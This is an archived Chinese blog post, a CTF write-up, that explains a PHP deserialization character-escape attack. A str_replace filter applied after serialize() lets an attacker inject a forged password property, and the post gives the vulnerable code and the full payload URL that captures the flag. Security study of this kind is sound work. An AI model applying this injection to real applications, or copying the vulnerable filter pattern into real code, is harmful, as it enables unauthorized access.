---
title: 【月饼杯】Serialize - str_replace字符逃逸
author: '214'
blog_name: 貳壹肆の博客
blog_url: https://www.214polaris.top/
source_url: https://www.214polaris.top/2023/10/08/Serialize-%E6%B3%A8%E5%85%A5-str-replace%E6%BC%8F%E6%B4%9E%E5%88%A9%E7%94%A8
published_at: '2023-10-07'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- 反序列化
- 字符逃逸
summary: Serialize 注入 - str_replace漏洞利用题目来自月饼杯 web1_此夜圆题目代码如下： 123456789101112131415161718192021222324252627282930313233343536<?phperror_reporting(0);class
  a{ public $un...
license: 版权归原作者所有
content_hash: sha256:00bccd746144121328f4ca066c139a201153dfb7caaa2a6b82b57ba61bf8324e
---

> **原文标题**：【月饼杯】Serialize - str_replace字符逃逸
> **作者 / 博客**：214（[貳壹肆の博客](https://www.214polaris.top/)）
> **原文链接**：<https://www.214polaris.top/2023/10/08/Serialize-%E6%B3%A8%E5%85%A5-str-replace%E6%BC%8F%E6%B4%9E%E5%88%A9%E7%94%A8>
> **发布日期**：2023-10-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Serialize 注入 - str_replace漏洞利用

题目来自月饼杯 web1_此夜圆
题目代码如下：

```javascript
<?php
error_reporting(0);

class a
{
    public $uname;
    public $password;
    public function __construct($uname,$password)
    {
        $this->uname=$uname;
        $this->password=$password;
    }
    public function __wakeup()
    {
            if($this->password==='yu22x')
            {
                include('flag.php');
                echo $flag;
            }
            else
            {
                echo 'wrong password';
            }
        }
    }

function filter($string){
    return str_replace('Firebasky','Firebaskyup',$string);
}

$uname=$_GET[1];
$password=1;
$ser=filter(serialize(new a($uname,$password)));
$test=unserialize($ser);
?>
```

这里我们发现__wakeup()函数里才有获取到 flag 的函数，不能绕过，这里只有一个 GET 修改 uname，说明就是要在 serialize 里覆盖 password 来获取到 flag。
看到有一个 filter 函数会套在 serialize 函数外面，这种格式会导致序列化后字符个数不匹配，在反序列化过程中，他会按照字符个数去匹配参数内容，如果不匹配那么 wakeup 函数就会失效，该参数也会清空，这里每出现一个Firebasky就会多两个字符，这样的话就允许我们模仿序列化后的格式去定义 password 来覆盖掉后面的 password，构造 password 会多下面这一部分。

```
;s:8:"password";s:5:"yu22x";}"
```

这里记得用 **;}”** 来结束结构，让后面的 password 无效。
一共多了 30 个字符，刚好是偶数，我们在 uname 里填入 15 个Firebasky，多出来的 15 个 up 就刚刚好把这部分掩盖掉，故构造 payload：

```
?1=FirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebaskyFirebasky";s:8:"password";s:5:"yu22x";}
```

即可获得 flag。
